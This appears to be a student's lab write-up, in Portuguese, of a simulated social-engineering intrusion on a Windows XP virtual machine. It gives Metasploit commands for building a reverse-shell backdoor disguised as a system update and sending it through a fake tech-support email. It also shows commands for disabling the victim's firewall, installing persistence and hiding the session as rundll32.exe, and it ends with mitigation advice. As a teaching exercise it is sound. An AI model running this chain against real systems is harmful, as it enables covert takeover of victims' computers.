# 1. Objetivo

Por meio de um laboratório próprio, montado exclusivamente para fins didáticos, o objetivo era de observar como poderia se realizar uma invasão ao se utilizar de engenharia social e, posteriormente, brechas abertas no sistema por um vítima fictícia.

# 2. Escopo e segurança

## 2.1. Tecnologias usadas

- Oracle Virtualbox
- VM Windows XP Home SP3
- VM Kali Linux
- Metasploit e meterpreter

## 2.2. Segurança

Abaixo são listadas configurações de segurança que foram realizadas com o intuito de manter o ambiente do laboratório seguro, ainda que fornecendo base para testes que poderiam ser executados na vida real.

- Ambas as máquinas virtuais foram criadas por meio de instalação no programa Oracle Virtualbox e não possuíam nenhum conteúdo sensível; sua criação foi única e exclusivamente para formar o laboratório que seria explorado durante os testes.
- Ambas as máquinas virtuais estavam **isoladas em redes host-only**, sem acesso à internet. 
- A máquina Windows XP foi deixada com a configuração de **firewall ativa** para simular um cenário mais realista, em que o usuário teria essa camada de proteção. Não havia antivírus instalado.
- Para evitar perda de dados durante os testes, foi criado um Snpashot da máquina Windows XP, que serviria como ponto de restauração em caso de comprometimento.

# 3. Ambiente

Como máquina atacada foi usado o sistema Windows XP Home SP3 instalado em uma máquina virtual. A escolha do sistema operacional se deu pois, ainda que seja um sistema operacional lançado em 2001, com suporte mainstream descontinuado desde 2009[^1], ainda existem empresas que mantém seu uso por conta de programas legados[^2] ou mesmo usuários domésticos que o utilizam por desinteresse em migrar para sistemas mais modernos. Considerando isso e o histórico de vulnerabilidades do sistema, foi decidido que essa seria a máquina ideal para o laboratório de testes. Essa máquina foi habilitada com firewall, usuário administrador com senha e sem acesso à internet.

Como máquina atacante foi utilizada uma máquina virtual com instalação do Kali Linux, conhecido por seu arsenal de ferramentas ideais para exploração de vulnerabilidades em diversos tipos de sistemas. Para a invasão, os recursos principais foram o framework Metasploit e seu payload Meterpreter.

# 4. Metodologia

## 4.1. Resumo do processo

1) Scanner com Nmap para identificar potenciais portas e ferramentas disponíveis. Por conta do firewall ativo, não houve identificação inicial de portas ou serviços que pudessem servir como brechas na invasão.
2) Para lidar com a ausência de portas e serviços expostos, foi criado um payload para estabelecer a conexão entre vítima e atacante. 
3) Por meio de simulação de email com a vítima fictícia, foi encaminhado um link para download do Backdoor com a instrução de que deveria ser baixado pois se tratava de uma atualização para o sistema.
4) Uma vez executado o programa, foi estabelecida a conexão entre máquinas. Para impedir futuros bloqueios, o firewall, até então ativo, foi desabilitado por meio do uso do shell da máquina atacada. O PID do processo também foi migrado para um programa legítimo, de forma que não fosse identificado facilmente.
5) Ainda para manter a pós-exploração e evitar desconexão, foi implantado um módulo de persistência do Metasploit. Ao fazer testes de reinicialização da máquina, foi possível constatar que a sessão com a máquina atacante era interrompida brevemente, mas logo reiniciada quando a máquina atacada era ligada novamente. O processo da conexão da invasão se manteve disfarçado como um processo legítimo.

## 4.2. Processo detalhado

**Observação:** Os IPs em prints e comandos escritos foram censurados por conta do princípio de segurança de anonimização.

1. Inicialmente foram realizados testes de scanner com o host alvo utilizando Nmap, mas devido ao firewall ativo na máquina Windows nenhum resultado relevante foi encontrado.

![Print de Nmap](/images/print1.png)

![print2.png](/images/print2.png)

![print3.png](/images/print3.png)

2. A partir disso, foi criado um payload que atuaria como Backdoor para criar a conexão entre a máquina Windows (vítima) e a máquina Linux (atacante). Usando o `msfconsole`, foi executado o comando:
   `msfvenom -p windows/meterpreter/reverse_tcp -a x86 platform windows -f exe LHOST=192.168.XX.XXX LPORT=4444 -o Update.exe`
   
   O arquivo foi criado como o formato .exe pois seria mais fácil de encaminhar à vítima fictícia como um arquivo de atualização. Considerando que é necessária a abertura do arquivo para a ativação do backdoor, encaminhá-lo como um arquivo executável que supostamente vai atualizar o sistema torna a história mais crível.

3. Como não havia uso de internet em ambas as máquinas virtuais, foi criado um servidor Apache na máquina Linux onde seria possível compartilhar o arquivo do Backdoor com a vítima fictícia. 
   `service apache2 start`
   
   Dentro desse servidor foi alocado o Backdoor por meio do comando `cp Update.exe /var/www/html`

4. Ainda na máquina Linux, foi realizada a configuração da escuta, para já deixar tudo pronto para quando a vítima fictícia executasse o Backdoor, assim a sessão seria estabelecida rapidamente.
   Para isso foi ativado o exploit genérico `multi/handler` e o payload `windows/meterpreter/reverse_tcp`, que funcionou com consistência adequada para os testes de invasão executados nesse laboratório. Para outros tipos de exploração poderia ser interessante utilizar payloads mais antigos como bind_shell ou shell, mas esse não foi o caso.
   Com o payload ativo, foram realizadas as configurações dos parâmetros `LHOST` com o IP da máquina atacante e `LPORT` como a porta 4444 que foi a configurada no payload gerado inicialmente.
   Em seguida, foi executado o comando `run`, que ativou a escuta na máquina atacante e aguardava enquanto a vítima fictícia não executava o Backdoor.

5. Foi simulado um envio de email se passando pelo Suporte Técnico da empresa da vítima fictícia. No conteúdo do email foi encaminhado o link `http://192.168.XX.XXX/Update.exe` e a orientação de que o arquivo deveria ser baixado e executado para que fossem feitas atualizações importantes no sistema.
   Uma vez aberto o arquivo, a sessão foi criada entre vítima e atacante a partir da porta 4444.
![print4.png](/images/print4.png)

![print5.png](/images/print5.png)

6. Dentro do Meterpreter conectado à máquina Windows, houve tentativa de desativar o firewall por meio do comando `run post/windows/manage/killfw`, mas a resposta do servidor foi de que não havia processos válidos. 
   Nesse caso, foi abordada outra via: acessar diretamente o shell da máquina invadida e executar o comando `netsh firewall set opmode disable`. Após tê-lo feito, o firewall da vítima ficou desabilitado.

![print6.png](images/print6.png)

7. Para manter a conexão com a vítima mesmo em caso de desligamento da máquina, foi estabelecido o usuário do módulo persistente do Metasploit. Para isso, foi retomado o acesso ao msfconsole usando o comando `background` para deixar a sessão 1 em segundo plano. 
   Usando o comando `search persistence platform:Windows` se localizou o exploit `exploit/windows/persistence/service`. Usando tal exploit, foi configurado o parâmetro LHOST apontando para a máquina atacante e, ao executá-lo, o resultado foi positivo.
   Observação: talvez por já ter executado o comando outras vezes, o exploit de persistence criou 3 sessões de uma vez, conforme pode ser observado no print. Para ter de manejar menos sessões, as excedentes foram excluídas usando o comando `sessions -k <ID>`

![print7.jpeg](/images/print7.jpeg)

![print8.jpeg](/images/print8.jpeg)

8. Depois, foi retomada a sessão do meterpreter usando o comando `sessions -i <ID da sessão>` e a sessão invasora foi disfarçada como uma sessão legítima do rundll32.exe usando o comando `migrate [PID]`.
9. Para testar a persistência da invasão, a máquina virtual Windows foi reiniciada diretamente, como o usuário padrão faria. No print abaixo é possível ver o momento em que a sessão invasora é encerrada por um momento (no trecho `session 1 closed. Reason: Died`, assim como `session 2...`), mas depois é reestabelecida, permitindo novo acesso à máquina.
   Observação: novamente, foram geradas sessões excedentes que depois foram extintas.

![print9.png](/images/print9.png)

10.  Ao verificar como se encontra o processo, é possível ver que mesmo reiniciando a máquina, a sessão maliciosa permanece disfarçada como rundll32.exe.

![print10.png](/images/print10.png)

# 5. Resultados

Após análise dos resultados do teste de invasão, foi possível constatar que o firewall do Windows, enquanto ativo, pode ajudar a proteger o sistema ao impedir o scanner de portas e serviços, mas não é capaz de impedir que invasões ocorram caso haja iniciativa do próprio usuário em permitir que brechas sejam criadas, como foi o caso do download e execução de um Backdoor por parte da vítima fictícia.

Uma vez dentro do sistema é possível observar que a ameaça pode se manter silenciosa ao disfarçar processos suspeitos como legítimos e alocar um arquivo para acesso persistente à máquina, impedindo a quebra da conexão mesmo através da reinicialização do sistema.

# 6. Recomendações de mitigação

Inicialmente, a primeira recomendação é para que seja feito o mais breve possível um levantamento de quando e como pode ser feita a migração para um sistema operacional mais atualizado, que ainda receba suporte, levando em consideração que o Windows XP não recebe atualizações no mainstream desde 2009 e no Windows Update desde 2017[^3].

Enquanto uma migração de sistema não é realizada, no entanto, existem recomendações que podem ser aplicadas para preservar o sistema e reduzir riscos, tais como:
- Manter antivírus e firewall das máquinas sempre ativo. Contratar/adquirir programas de antivírus atuais que operem em Windows XP.
- Educar os usuários sobre os riscos de se interagir com links e arquivos suspeitos; realizar campanhas para reforçar a política de segurança da empresa.
- Orientar aos usuários os meios e canais pelos quais o suporte técnico entrará em contato com estes caso haja necessidade, para minimizar as chances de sucesso de técnicas de engenharia social.

# 7. Conclusões

Ao término do laboratório foi possível constatar que mesmo havendo firewall ativo, a ação de um atacante não necessariamente é barrada caso um usuário da rede interna acabe interagindo com links e/ou softwares maliciosos.

O ambiente era simulado e controlado, acessível ao estudante por ambos os lados (vítima e atacante), porém nem por isso significa que a invasão ocorreu apenas por essa conveniência. Muitos ataques bem sucedidos se iniciam através da engenharia social, onde um usuário interno é enganado a fornecer credenciais ou interagir com software malicioso, portanto é, de toda forma, imprescindível a educação do usuário e a devida orientação sobre os canais corretos para contato com o suporte técnico.


# 8. Referências

[^1]: **Microsoft.** Windows XP. Disponível em: <https://learn.microsoft.com/en-us/lifecycle/products/windows-xp> Acessado em 19 de dez. de 2026.

[^2]: **CNET.** Hospital devices exposed to hacking with unsupported operating systems. Disponível em: <https://www.cnet.com/health/medical/hospital-devices-exposed-to-hacking-with-unsupported-operating-systems/> Acessado em 19 de dez. de 2026. 

[^3]: **Microsoft.** Catálogo Microsoft Update. Disponível em: <https://www.catalog.update.microsoft.com/Search.aspx?q=XP+update&scol=DateComputed&sdir=desc> Acessado em 19 de dez. de 2026.
